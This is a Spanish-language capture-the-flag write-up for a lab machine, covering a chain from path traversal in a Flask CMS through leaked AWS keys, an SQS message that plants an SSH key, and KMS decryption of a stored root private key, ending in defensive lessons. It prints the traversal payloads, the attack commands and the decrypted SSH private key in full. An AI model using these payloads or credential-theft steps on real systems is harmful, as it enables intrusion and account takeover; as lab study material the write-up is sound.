# Writeup: Queued (HackSmarter — Media)

Queued es una máquina **Media** que simula el entorno cloud de una pequeña empresa de desarrollo de software. La aplicación web `Nyan CMS`, construida en **Flask** y servida por **Werkzeug** sobre una instancia EC2 de AWS, expone un endpoint `/editor` vulnerable a **path traversal / LFI** que permite leer archivos arbitrarios del servidor. A través de `/proc/self/environ` se filtran **credenciales de AWS** del rol de instancia, lo que permite enumerar el entorno cloud. Con esas credenciales se descubre una cola **SQS** en la que el atacante puede **enviar mensajes**, y se abusa de un consumidor que interpreta el campo `filename` para escribir una **clave pública SSH** en `~/.ssh/authorized_keys` de la cuenta `gregor`, obteniendo acceso al host. Desde ahí se extraen las credenciales AWS de `gregor`, se descubre un bucket **S3** con un archivo `access.enc` cifrado con **KMS**, y al descifrarlo se obtiene la **clave privada SSH de `root`**, permitiendo la escalada final.

---

## Objetivo

Una pequeña empresa de desarrollo de software te ha contratado para probar su postura de seguridad web y cloud. Debes obtener un foothold inicial y escalar privilegios dentro de la instancia EC2 que ejecuta la aplicación. Han plantado flags dentro de la instancia EC2. Recupera ambas flags para demostrar el impacto.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 100.61.142.141 -oG allPorts
```

**Resultado:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-09 13:49 -0500
Initiating SYN Stealth Scan at 13:49
Scanning 100.61.142.141 [65535 ports]
Discovered open port 8080/tcp on 100.61.142.141
Discovered open port 22/tcp on 100.61.142.141
SYN Stealth Scan Timing: About 22.84% done; ETC: 13:51 (0:01:44 remaining)
SYN Stealth Scan Timing: About 44.41% done; ETC: 13:52 (0:01:27 remaining)
SYN Stealth Scan Timing: About 61.11% done; ETC: 13:52 (0:01:10 remaining)
Completed SYN Stealth Scan at 13:52, 164.72s elapsed (65535 total ports)
Nmap scan report for 100.61.142.141
Host is up, received user-set (0.086s latency).
Scanned at 2026-12-09 13:49:35 EST for 165s
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE    REASON
22/tcp   open  ssh        syn-ack ttl 55
8080/tcp open  http-proxy syn-ack ttl 53

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 164.91 seconds
           Raw packets sent: 131189 (5.772MB) | Rcvd: 221 (16.942KB)
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 22,8080 100.61.142.141 -Pn -oN targeted
```

**Resultado:**

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-09 13:54 -0500
Nmap scan report for ec2-100-61-142-141.compute-1.amazonaws.com (100.61.142.141)
Host is up (0.19s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 86:66:87:a5:10:23:9e:ba:7b:b1:7f:a7:73:9f:81:47 (ECDSA)
|_  256 fc:52:db:4e:29:4f:73:d3:7f:10:50:58:fc:eb:3d:3e (ED25519)
8080/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.12.3)
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
|_http-title: Nyan CMS \xE2\x99\xA1 Home
Service Info: OS: Linux; CPE: cpe:/o:linux:kernel
```

**Observaciones clave:**

- El hostname `ec2-100-61-142-141.compute-1.amazonaws.com` confirma que el objetivo es una **instancia EC2** en AWS (`us-east-1`).
- **SSH** en el puerto 22.
- **HTTP** en el puerto 8080 servido por **Werkzeug 3.0.1** sobre **Python 3.12.3**, el servidor de desarrollo de Flask (no un servidor WSGI de producción como Gunicorn).
- El título "Nyan CMS ♡ Home" revela el nombre de la aplicación.

---

## Fase 2: Enumeración de la aplicación web

En el puerto 8080 corre **Nyan CMS**, un gestor de contenido minimalista. Al analizar la web se descubre una funcionalidad interesante en el endpoint **`/editor`**, que permite abrir y guardar archivos. La petición es:

**Solicitud:**

```http
GET /editor?file=test.html HTTP/1.1
Host: 100.61.142.141:8080
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Referer: http://100.61.142.141:8080/editor
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

**Respuesta (extracto):**

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.0.1 Python/3.12.3
Date: Wed, 09 Dec 2026 19:00:07 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 2521
Vary: Cookie
Connection: close


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Nyan CMS ♡ Editor</title>
    <link rel="stylesheet" href="/static/style.css">
</head>
<body>

<div class="site-wrapper">

    <nav class="navbar">
        <a href="/" class="logo">♡ Nyan CMS</a>
        <div class="nav-links">
            <a href="/">Home</a>
            <a href="/editor">Editor</a>
        </div>
    </nav>

    <main class="editor-content">

        <div class="editor-header">
            <h1>♡ Little Editor</h1>
            <p>Manage your little corner of the internet!</p>
        </div>

        <!-- File Browser -->
        <section class="file-browser">

            <h2>♡ Your Files</h2>

            <p class="file-description">
                Select a file to open and edit it!
            </p>

            <div class="file-list">

                    <a
                        href="/editor?file=test.html"
                        class="file-item active"
                    >
                        <span>📄 test.html</span>
                        <span>→</span>
                    </a>

            </div>

        </section>

        <!-- Text Editor -->
        <form method="POST" action="/editor" class="editor-box">

            <h2>♡ Text Editor</h2>

            <label for="filename">Filename</label>

            <input
                type="text"
                id="filename"
                name="filename"
                placeholder="example.html"
                value="test.html"
                required
            >

            <label for="content">Your text</label>

            <textarea
                id="content"
                name="content"
                placeholder="Start writing your masterpiece here... ฅ^•ﻌ•^ฅ"
                spellcheck="false"
            >test</textarea>

            <div class="editor-footer">

                <span class="editor-hint">
                    ✧ Changes are saved to your content folder.
                </span>

                <button type="submit" class="cute-button">
                    ♡ Save File
                </button>

            </div>

        </form>

        <a href="/" class="back-link">← Back to homepage</a>

    </main>

    <footer>
        <p>Made with ♡ by <strong>LainIllusion</strong></p>
    </footer>

</div>

</body>
</html>
```

**Hallazgo:** el parámetro `file` controla qué archivo se abre en el editor. El formulario también permite **guardar** contenido en un archivo con el nombre especificado en el campo `filename`. Ambos parámetros son controlados por el usuario.

---

## Fase 3: Path Traversal / LFI

Al cambiar `test.html` por una ruta absoluta como `/etc/passwd`, el servidor devuelve su contenido:

**Solicitud:**

```http
GET /editor?file=/etc/passwd HTTP/1.1
```

**Respuesta (extracto):**

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
ec2-instance-connect:x:109:65534::/nonexistent:/usr/sbin/nologin
_chrony:x:110:112:Chrony daemon,,,:/var/lib/chrony:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
gregor:x:1001:1001::/home/gregor:/bin/bash
```

**Hallazgo:** la aplicación es vulnerable a **path traversal / LFI**. El servidor devuelve el contenido de cualquier archivo legible por `www-data`. Los usuarios con shell son `ubuntu` (1000) y `gregor` (1001). El análisis del código vulnerable se detalla al final del writeup, en la Fase 8.5.

---

## Fase 4: Filtración de credenciales AWS vía `/proc/self/environ`

La lectura de `/proc/self/environ` devuelve las **variables de entorno del proceso** que ejecuta la aplicación (el proceso de Flask bajo `www-data`):

**Solicitud:**

```http
GET /editor?file=/proc/self/environ HTTP/1.1
```

**Resultado (extracto):**

```
LANG=C.UTF-8�PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/snap/bin�USER=www-data�LOGNAME=www-data�HOME=/var/www�INVOCATION_ID=86e6a99b1b2d4b29b79deadfb050b9d3�JOURNAL_STREAM=10:13815�SYSTEMD_EXEC_PID=2038�MEMORY_PRESSURE_WATCH=/sys/fs/cgroup/system.slice/nyan-cms.service/memory.pressure�MEMORY_PRESSURE_WRITE=c29tZSAyMDAwMDAgMjAwMDAwMAA=�PYTHONUNBUFFERED=1�AWS_ACCESS_KEY_ID=AKIA****************�AWS_SECRET_ACCESS_KEY=****************************************�AWS_DEFAULT_REGION=us-east-1�
```

**Hallazgo:** las variables de entorno del proceso incluyen credenciales de AWS:
- `AWS_ACCESS_KEY_ID=AKIA...` (censurado)
- `AWS_SECRET_ACCESS_KEY=...` (censurado)
- `AWS_DEFAULT_REGION=us-east-1`

**Análisis:** la aplicación Flask se ejecuta bajo systemd como `www-data` con las credenciales AWS inyectadas en el entorno. Es una **mala práctica**: las credenciales deberían obtenerse de un **rol de instancia** (IMDS) o de **AWS Secrets Manager**, no estar hardcodeadas en el entorno del servicio. Cualquier LFI que permita leer `/proc/self/environ` las expone.

---

## Fase 5: Enumeración de AWS

### 5.1 Configuración del perfil

Configuramos las credenciales con un perfil dedicado:

```bash
aws configure --profile nyan-user
```

```
AWS Access Key ID [****************BJSR]: AKIA****************
AWS Secret Access Key [****************C9Tq]: ****************************************
Default region name [us-east-1]:
Default output format [json]:
```

Verificamos la identidad:

```bash
aws sts get-caller-identity --profile nyan-user
```

**Resultado:**

```json
{
    "UserId": "AIDATRH5RWOWF3ADGOW2O",
    "Account": "243197391788",
    "Arn": "arn:aws:iam::243197391788:user/web"
}
```

**Hallazgo:** las credenciales pertenecen al usuario IAM **`web`** en la cuenta `243197391788`. Es un usuario permanente (`AKIA`), no un rol asumido (`ASIA`), lo que significa que no expiran automáticamente.

### 5.2 Enumeración de servicios

Se probaron varios servicios (Lambda, ECS, S3) sin resultados significativos. Sin embargo, **SQS** devolvió una cola:

```bash
aws sqs list-queues --profile nyan-user
```

**Resultado:**

```json
{
    "QueueUrls": [
        "https://sqs.us-east-1.amazonaws.com/243197391788/reports"
    ]
}
```

Intentamos leer los atributos y los mensajes de la cola:

```bash
aws sqs get-queue-attributes --queue-url https://sqs.us-east-1.amazonaws.com/243197391788/reports --profile nyan-user
aws sqs receive-message --queue-url https://sqs.us-east-1.amazonaws.com/243197391788/reports --profile nyan-user
```

**Resultado:** ambos comandos no devuelven nada. El usuario `web` **no tiene permisos de lectura** sobre la cola.

**Hallazgo:** el usuario `web` **sí puede enviar mensajes** a la cola `reports`. La aplicación tiene un consumidor que procesa esos mensajes y usa el campo `filename` para escribir archivos.

---

## Fase 6: Foothold vía SQS + `authorized_keys`

### 6.1 Estrategia

El consumidor de la cola `reports` interpreta mensajes con la forma `filename=..., content=...` y escribe `content` en `filename` usando la misma lógica vulnerable de `get_safe_path`. Aprovechando el path traversal, podemos escribir en `~/.ssh/authorized_keys` del usuario `gregor` (identificado en `/etc/passwd`) una clave pública SSH que controlemos, y luego autenticarnos como `gregor` por SSH.

### 6.2 Sobre el formato `filename=..., content=...`

Es importante aclarar que **`filename` no es un campo predefinido de SQS**. SQS no tiene esquema: un mensaje es un **blob de texto o binario** (hasta 256 KB) que el productor decide qué contiene y el consumidor decide cómo interpretarlo. No hay validación de formato por parte de SQS.

El formato `filename=..., content=...` es **específico del consumidor** de la cola `reports`. ¿Cómo se descubrió? **Se infirió a partir del formulario `/editor`**:

- El formulario HTML de `/editor` tiene dos campos: `filename` y `content`.
- El código de `app.py` usa `request.form.get("filename")` y `request.form.get("content")` para leer y escribir archivos.
- La suposición razonable es que el consumidor de la cola **reutiliza el mismo código o los mismos nombres de campo** para procesar los mensajes. Es una inferencia basada en la coherencia del desarrollo: si el editor web usa `filename` y `content`, el worker de la cola probablemente también.

### 6.3 Generación de la clave SSH

```bash
ssh-keygen -q -N '' -f sshkey
```

**Resultado:** se generan `sshkey` (clave privada) y `sshkey.pub` (clave pública).

### 6.4 Envío del mensaje a SQS

El mensaje inyecta un `filename` con path traversal hacia `.ssh/authorized_keys` y el contenido es la clave pública:

```bash
aws sqs send-message \
  --message-body "filename=../.ssh/authorized_keys, content=$(cat sshkey.pub)" \
  --queue-url https://sqs.us-east-1.amazonaws.com/243197391788/reports \
  --profile nyan-user
```

**Resultado:**

```json
{
    "MD5OfMessageBody": "d15fddd64e4d821f0ebfa05fdf85acae",
    "MessageId": "68d9383e-bee5-4425-a810-f19145cb31c5"
}
```

**Análisis del payload:**

- **`filename=../.ssh/authorized_keys`**: usando el path traversal, el consumidor resuelve la ruta desde su directorio de trabajo (probablemente `/home/gregor/reports` o similar, dado que `gregor` tiene un directorio `reports` en su home). El `../` sube un nivel y llega a `/home/gregor/.ssh/authorized_keys`.
- **`content=$(cat sshkey.pub)`**: el contenido es la clave pública SSH generada.

**Hallazgo:** el consumidor de la cola escribe la clave pública en `authorized_keys` de `gregor`. Ahora podemos autenticarnos por SSH.

### 6.5 Acceso SSH como `gregor`

```bash
ssh gregor@100.53.62.69 -i sshkey
```

**Resultado:**

```
Welcome to Ubuntu 24.04.5 LTS (GNU/Linux 7.0.0-1021-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Wed Dec  9 22:12:24 UTC 2026

  System load:  0.06               Temperature:           -273.1 C
  Usage of /:   21.7% of 10.58GB   Processes:             116
  Memory usage: 30%                Users logged in:       0
  Swap usage:   0%                 IPv4 address for ens5: 10.20.1.189

Expanded Security Maintenance for Applications is not enabled.

20 updates can be applied immediately.
20 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

gregor@ip-10-20-1-189:~$ id
uid=1001(gregor) gid=1001(gregor) groups=1001(gregor)
gregor@ip-10-20-1-189:~$ ls
reports  snap  user.txt
```

**Hallazgo:** acceso como **`gregor`** (uid 1001). La flag de usuario está en `~/user.txt`.

---

## Fase 7: Enumeración como `gregor` y credenciales AWS de mayor privilegio

En el home de `gregor` se encuentran credenciales AWS adicionales:

```bash
cat .aws/*
```

**Resultado:**

```
cat: .aws/cli: Is a directory
[default]
region=us-east-1
output=json
[default]
aws_access_key_id=AKIA****************
aws_secret_access_key=****************************************
```

**Hallazgo:** `gregor` tiene credenciales AWS en `~/.aws/credentials`. Las configuramos en un nuevo perfil:

```bash
aws configure --profile gregor-user
```

```
AWS Access Key ID [None]: AKIA****************
AWS Secret Access Key [None]: ****************************************
Default region name [None]: us-east-1
Default output format [None]: json
```

Verificamos la identidad:

```bash
aws sts get-caller-identity --profile gregor-user
```

**Resultado:**

```json
{
    "UserId": "AIDATRH5RWOWP3F6NZP37",
    "Account": "243197391788",
    "Arn": "arn:aws:iam::243197391788:user/gregor"
}
```

**Hallazgo:** las credenciales pertenecen al usuario IAM **`gregor`**. Es un usuario distinto de `web` y probablemente tiene permisos más amplios.

---

## Fase 8: Análisis del bucket S3 y descifrado KMS

### 8.1 Enumeración del bucket

Con `gregor-user`, listamos los buckets accesibles:

```bash
aws s3 ls --profile gregor-user
```

**Resultado:**

```
2026-12-09 16:49:29 backups-eb9f1806
```

Listamos el contenido del bucket:

```bash
aws s3 ls s3://backups-eb9f1806 --recursive --profile gregor-user
```

**Resultado:**

```
2026-12-09 16:49:35        897 access.enc
2026-12-09 16:49:30       5057 nyan-cms/nyan-cms-build.zip
```

**Hallazgo:** el bucket contiene dos archivos:
- **`access.enc`**: un archivo cifrado.
- **`nyan-cms/nyan-cms-build.zip`**: el código fuente de la aplicación.

Descargamos ambos:

```bash
aws s3 cp s3://backups-eb9f1806 . --recursive --profile gregor-user
```

**Resultado:**

```
download: s3://backups-eb9f1806/access.enc to ./access.enc
download: s3://backups-eb9f1806/nyan-cms/nyan-cms-build.zip to nyan-cms/nyan-cms-build.zip
```

### 8.2 Estructura de `access.enc`

```bash
cat access.enc
```

**Resultado:**

```json
{
    "CiphertextBlob": "AQICAHgP+cpHt5CaI7fgkNwwdKTqlBYpI13PfQQcndSXIoiBRAEjjE9vqKPo569zkVodgCorAAAB9zCCAfMGCSqGSIb3DQEHBqCCAeQwggHgAgEAMIIB2QYJKoZIhvcNAQcBMB4GCWCGSAFlAwQBLjARBAy/ZkC/Z4fGFvoLepUCARCAggGq1s3sQH4DQTZtvjnQPe8kd8YGLcGkjLNF6RyUGBX6O1871a/ALDaHRvdOCbaSe0j0RCkWLbb2UTFjoUN3dYwHOj9496c9ofncRDMgrav/B05PEBBm5qw93DlVbK/bhg7UKtZS7uMJKG/Ytcnb+wrjqJ7C2VCryoPvhCZeFjt/VyDLX7DMskg6zKKmoqkppEI5RytmdWn4xePPQk0diDSB5rNoCWYWc2wff6AslSpyiTYN3Denicg1BCuZcjbcYn6i8E/YxMz0RcEuTaLEO0nhLFaoBUQZSwCriHf8oirkHzBUxbVAS2Y3AOWIolP1ghC8e24lsnwIGsi+ZmXpHd+y/hItCrJSYlF3zZB4wYzcQIM4Y+SQr93TyFago0bVPyHbyOfPcYuwNWPRfGywjO6pktsY/VxeP6/hkdzv/0jXC/yvDn2eUrobh7OB0oIhejHEPHdJ7cjPCv2fapUdUvEQ0VrcLM6P9Gp8tF6BLX3yJcdf/JG1bwOC8vY7TeIiSQgyOsZ1LQ9PuGqaxzmnwaNfaLJjeMcjVnICz+2hgKeaXLFLsqouhVDMYT4f",
    "EncryptionAlgorithm": "SYMMETRIC_DEFAULT",
    "KeyId": "arn:aws:kms:us-east-1:243197391788:key/22129585-8959-4278-8a05-e7b48e77f463"
}
```

**Análisis de la estructura:**

El archivo `access.enc` contiene un **JSON** con tres campos:

- **`CiphertextBlob`**: el bloque de datos cifrados, codificado en **Base64**. Es el resultado de cifrar los datos originales con una clave de KMS.
- **`EncryptionAlgorithm`**: `SYMMETRIC_DEFAULT`, que indica el algoritmo de cifrado simétrico usado (AES-256-GCM por defecto en KMS para claves simétricas).
- **`KeyId`**: el ARN de la **clave KMS** utilizada para cifrar. Es `arn:aws:kms:us-east-1:243197391788:key/22129585-8959-4278-8a05-e7b48e77f463`.

### 8.3 ¿Qué es AWS KMS y qué es un `CiphertextBlob`?

**AWS KMS (Key Management Service)** es un servicio gestionado de AWS que permite **crear y gestionar claves criptográficas** y **cifrar/descifrar datos** sin que el usuario tenga que manejar el material de la clave directamente. KMS es la base de la mayoría de los esquemas de cifrado en AWS (S3, EBS, RDS, etc.) y también se puede usar para cifrar datos propios a través de las operaciones `Encrypt` y `Decrypt`.

**Flujo típico con KMS:**

1. El usuario (o la aplicación) llama a **`kms:Encrypt`** con los datos en claro (plaintext) y el ID de una clave KMS.
2. KMS devuelve un **`CiphertextBlob`**: un bloque de bytes que contiene los datos cifrados **y los metadatos** necesarios para descifrarlos (qué clave se usó, el algoritmo, etc.).
3. Para descifrar, el usuario llama a **`kms:Decrypt`** con el `CiphertextBlob`. KMS comprueba que el llamante tiene permiso `kms:Decrypt` sobre la clave referenciada, y devuelve el plaintext.

**Propiedades clave del `CiphertextBlob`:**

- **Es autocontenido**: incluye la referencia a la clave KMS que se usó para cifrar. Al llamar a `Decrypt`, solo hay que pasar el blob; KMS sabe qué clave buscar.
- **Está codificado en Base64** cuando se transmite por API/JSON/CLI. Internamente son bytes binarios.
- **Límite de tamaño**: las operaciones `Encrypt`/`Decrypt` de KMS aceptan hasta **4 KB** de datos. Para datos más grandes, se usa el patrón de **envelope encryption**: KMS cifra una **data key** (clave simétrica local), y esa data key cifra los datos grandes. El `CiphertextBlob` que vemos aquí es el resultado de cifrar directamente un dato pequeño, por lo que cabe en el límite de 4 KB.
- **Control de acceso**: `Decrypt` requiere permiso IAM sobre la clave KMS (`kms:Decrypt`). Sin ese permiso, aunque tengas el `CiphertextBlob`, **no puedes descifrarlo**. La seguridad de KMS se basa en IAM + políticas de clave, no en la posesión del blob.

### 8.4 Descifrado del `CiphertextBlob`

Desciframos el blob con `aws kms decrypt`. El comando lee el blob desde un archivo (`fileb://`), extrae el campo `CiphertextBlob` del JSON, lo decodifica de Base64 y lo pasa a KMS. El resultado (`Plaintext`) viene en Base64 y se decodifica con `base64 -d`:

```bash
aws kms decrypt \
  --ciphertext-blob fileb://<(echo -n '<base64_del_ciphertext_blob>' | base64 -d) \
  --output text \
  --query Plaintext \
  --profile gregor-user | base64 -d
```

**Resultado:**

```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACAjbNweMPmvr+84jy8WSjtK5loluipYTe/vPnQG5IKiEAAAAJAFTrNQBU6z
UAAAAAtzc2gtZWQyNTUxOQAAACAjbNweMPmvr+84jy8WSjtK5loluipYTe/vPnQG5IKiEA
AAAEAZyHOTUwUdc82H7yvvHr0JOubGZ+WQ6AfMsSAfKOZnqCNs3B4w+a+v7ziPLxZKO0rm
WiW6KlhN7+8+dAbkgqIQAAAAC3Jvb3RAcXVldWVkAQI=
-----END OPENSSH PRIVATE KEY-----
```

**Hallazgo:** el `Plaintext` descifrado es una **clave privada SSH** en formato OpenSSH. La clave se guarda en un archivo `sshkey` y se usa para autenticarse como `root` en `127.0.0.1`.

**Análisis:** el equipo de la empresa guardó una copia de la clave privada de `root` en un bucket S3, cifrada con KMS. La intención era protegerla, pero el **control de acceso de KMS** no era el adecuado: cualquier usuario con `kms:Decrypt` sobre la clave (como `gregor`) podía descifrarla. La seguridad de KMS depende **exclusivamente** de las políticas IAM y de clave.

### 8.5 Análisis del código fuente de la aplicación

El archivo `nyan-cms-build.zip` contiene el código fuente de la aplicación. Al descomprimirlo:

```bash
unzip -l nyan-cms/nyan-cms-build.zip
```

**Resultado:**

```
Archive:  nyan-cms/nyan-cms-build.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
     1879  2049-01-01 00:00   app.py
        4  2049-01-01 00:00   content/test.html
     6200  2049-01-01 00:00   static/style.css
     3123  2049-01-01 00:00   templates/editor.html
     2099  2049-01-01 00:00   templates/index.html
---------                     -------
    13305                     5 files
```

El archivo `app.py` es el código vulnerable:

```python
from flask import Flask, render_template, request, redirect, url_for, flash
from pathlib import Path
from werkzeug.utils import secure_filename
import os

app = Flask(__name__)
app.secret_key = "nyan-cms-secret-key"

CONTENT_DIR = Path(app.root_path) / "content"
CONTENT_DIR.mkdir(exist_ok=True)

DISALLOWED_EXTENSIONS = {".py"}

def get_safe_path(filename):
    if not filename:
        return None
    filepath = CONTENT_DIR / filename
    if filepath.suffix.lower() in DISALLOWED_EXTENSIONS:
        return None
    return filepath

def get_files():
    return sorted(
        file.name
        for file in CONTENT_DIR.iterdir()
        if file.is_file()
        and file.suffix.lower() not in DISALLOWED_EXTENSIONS
    )

@app.route("/")
def index():
    return render_template("index.html")

@app.route("/editor", methods=["GET", "POST"])
def editor():
    if request.method == "POST":
        filename = request.form.get("filename", "")
        content = request.form.get("content", "")

        filepath = get_safe_path(filename)

        if filepath is None:
            flash("Invalid filename or file type!")
            return redirect(url_for("editor"))

        filepath.write_text(content, encoding="utf-8")

        flash(f"Yay! {filename} was saved successfully! ♡")

        return redirect(url_for("editor", file=filename))

    filename = request.args.get("file", "")
    content = ""

    if filename:
        filepath = get_safe_path(filename)

        if filepath and filepath.is_file():
            filename = filepath.name
            content = filepath.read_text(encoding="utf-8")
        else:
            flash("File not found!")

    return render_template(
        "editor.html",
        filename=filename,
        content=content,
        files=get_files()
    )

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)
```

**Análisis de la causa raíz:**

1. **`pathlib` descarta la base si `filename` es absoluto.** En Python, `Path("/var/www/content") / "/etc/passwd"` devuelve `Path("/etc/passwd")` porque, al unir una ruta absoluta, `pathlib` reemplaza el path completo. Por eso `/editor?file=/etc/passwd` funciona directamente.

2. **`..` no se normaliza ni se valida.** Si `filename` es relativo pero contiene `../`, la ruta se resuelve al leer o escribir. Por ejemplo, `../../.ssh/authorized_keys` desde `/var/www/content` llega a `/var/www/.ssh/authorized_keys` o, con suficientes `..`, a `/home/gregor/.ssh/authorized_keys`.

3. **La blocklist de extensiones es irrelevante.** Solo bloquea `.py`, pero permite `.ssh/authorized_keys`, `.bashrc`, `authorized_keys`, etc. No hay allowlist ni comprobación de que la ruta resuelta esté dentro de `CONTENT_DIR`. La comprobación correcta sería usar `filepath.resolve()` y verificar que `CONTENT_DIR.resolve() in filepath.parents`, además de rechazar rutas absolutas y `..` explícitamente.

4. **`app.secret_key` está hardcodeada** (`"nyan-cms-secret-key"`), lo que permite forjar cookies de sesión de Flask si se necesita.

5. **El servidor de desarrollo de Flask (`app.run`) se usa en producción.** Werkzeug no está diseñado para producción (sin TLS, sin concurrencia, con el debugger interactivo si se habilita).

**Impacto:** la misma función se usa para **leer** (`request.args.get("file")`) y para **escribir** (`request.form.get("filename")`). Por tanto, no solo se pueden leer archivos arbitrarios: también se pueden **escribir** archivos arbitrarios en cualquier ruta escribible por `www-data`.

---

## Fase 9: Escalada a `root`

Con la clave privada de `root` descifrada, la guardamos en un archivo `sshkey`, ajustamos permisos y nos autenticamos como `root`:

```bash
nano sshkey
chmod 600 sshkey
ssh root@127.0.0.1 -i sshkey
```

**Resultado:**

```
root@ip-10-20-1-189:~# id
uid=0(root) gid=0(root) groups=0(root)
root@ip-10-20-1-189:~# ls
root.txt  snap
```

**Hallazgo:** acceso como **`root`**. La flag final está en `~/root.txt`. La escalada está completa.

---

## 📌 Conclusión

1. **Reconocimiento** → instancia EC2 con SSH (22) y Werkzeug/Flask (8080).
2. **Enumeración web** → `Nyan CMS` con endpoint `/editor` que lee y escribe archivos.
3. **Path Traversal / LFI** → `file=/etc/passwd` confirma lectura arbitraria; el código vulnerable usa `pathlib` sin normalizar ni validar.
4. **Filtración de credenciales AWS** → `/proc/self/environ` expone `AWS_ACCESS_KEY_ID` y `AWS_SECRET_ACCESS_KEY` del usuario IAM `web`.
5. **Enumeración AWS** → SQS `reports` accesible para envío; el consumidor escribe archivos con la misma lógica vulnerable.
6. **Foothold** → clave pública SSH inyectada en `~/.ssh/authorized_keys` de `gregor` (formato `filename=..., content=...` inferido del formulario `/editor`) → acceso SSH como `gregor`.
7. **Credenciales de `gregor`** → `~/.aws/credentials` con permisos más amplios.
8. **Bucket S3** → `backups-eb9f1806` contiene `access.enc` (cifrado con KMS) y el código fuente de la aplicación.
9. **KMS** → `kms:Decrypt` permite descifrar `access.enc` → clave privada SSH de `root`.
10. **Escalada** → SSH como `root` → flag final.

---

## 📚 Lecciones aprendidas

1. **`pathlib` no normaliza ni valida rutas por sí solo**  
   `Path(base) / filename` descarta `base` si `filename` es absoluto, y no bloquea `..`. Para validar correctamente, hay que usar `filepath.resolve()` y comprobar que `CONTENT_DIR.resolve() in filepath.parents`, rechazar rutas absolutas y rechazar `..` explícitamente. Una blocklist de extensiones (`.py`) es irrelevante si el resto de rutas está permitido.

2. **`/proc/self/environ` expone secretos del proceso**  
   Cualquier LFI que permita leer `/proc/self/environ` filtra las variables de entorno del proceso, incluidas credenciales de AWS, tokens y contraseñas. Las credenciales deben obtenerse de un **rol de instancia (IMDS)** o de **AWS Secrets Manager**, no inyectarse en el entorno del servicio.

3. **Las credenciales `AKIA` son permanentes**  
   Las credenciales del usuario IAM `web` eran `AKIA...` (permanentes, sin expiración). La rotación de claves `AKIA` debe ser agresiva y monitorizada. Preferir roles asumidos (`ASIA`) con credenciales efímeras.

4. **Los consumidores de colas no deben confiar en el `filename` del mensaje**  
   El consumidor de SQS interpretaba `filename` y escribía en él usando la misma lógica vulnerable. Cualquier mensaje de la cola podía escribir archivos arbitrarios. Validar el `filename` contra una allowlist y normalizar la ruta antes de escribir. Además, el **formato del mensaje no es estándar de SQS**: es una convención del consumidor que debe documentarse y validarse.

5. **KMS protege el material criptográfico, pero no la autorización**  
   El cifrado con KMS es seguro **siempre que las políticas IAM y de clave restrinjan `kms:Decrypt`**. Si un usuario comprometido tiene `kms:Decrypt` sobre la clave, el cifrado no protege nada. El `CiphertextBlob` es autocontenido, pero inútil sin permiso sobre la clave.

6. **Los buckets de backups no deben contener claves privadas**  
   El bucket `backups-eb9f1806` contenía la clave privada de `root`, aunque cifrada. La combinación de un bucket accesible + KMS con permisos laxos comprometió el host. Las claves privadas no deben almacenarse en S3, ni siquiera cifradas; si es imprescindible, usar KMS con políticas estrictas y auditoría de accesos.
